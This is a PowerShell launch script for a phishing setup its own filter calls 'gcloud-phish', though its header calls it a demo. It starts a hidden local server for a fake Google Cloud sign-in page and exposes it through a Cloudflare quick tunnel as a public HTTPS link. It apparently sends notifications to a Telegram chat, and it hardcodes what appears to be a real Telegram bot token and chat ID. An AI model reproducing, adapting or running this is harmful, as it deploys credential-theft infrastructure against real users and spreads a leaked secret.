# Starts the Google Cloud sign-in demo with Telegram notifications
# and exposes it through a Cloudflare quick tunnel (public HTTPS URL).
# Usage: .\start.ps1

$ErrorActionPreference = "Stop"
$port = 3001

# --- Configuration (edit these) ---
$env:TELEGRAM_BOT_TOKEN = "8691968923:AAHkA-9bNcjLuGkq9j2PxtVfNcnROPoIViI"
$env:TELEGRAM_CHAT_ID    = "8483783846"
# ----------------------------------

$env:PORT = $port
$env:HOST = "127.0.0.1"

# Stop any leftovers from previous runs
Get-Process cloudflared -ErrorAction SilentlyContinue | Stop-Process -Force
Get-CimInstance Win32_Process -Filter "Name = 'node.exe'" |
  Where-Object { $_.CommandLine -like "*gcloud-phish*server.js*" } |
  ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }

Write-Host "[1/2] Starting local server on 127.0.0.1:$port ..."
Start-Process -FilePath "node" -ArgumentList "server.js" -WorkingDirectory $PSScriptRoot -WindowStyle Hidden
Start-Sleep -Seconds 2

if (-not (Test-Path "$PSScriptRoot\cloudflared.exe")) {
  Write-Error "cloudflared.exe not found. Download it first: https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-amd64.exe"
}

Write-Host "[2/2] Starting Cloudflare tunnel..."
& "$PSScriptRoot\cloudflared.exe" tunnel --url "http://127.0.0.1:$port"
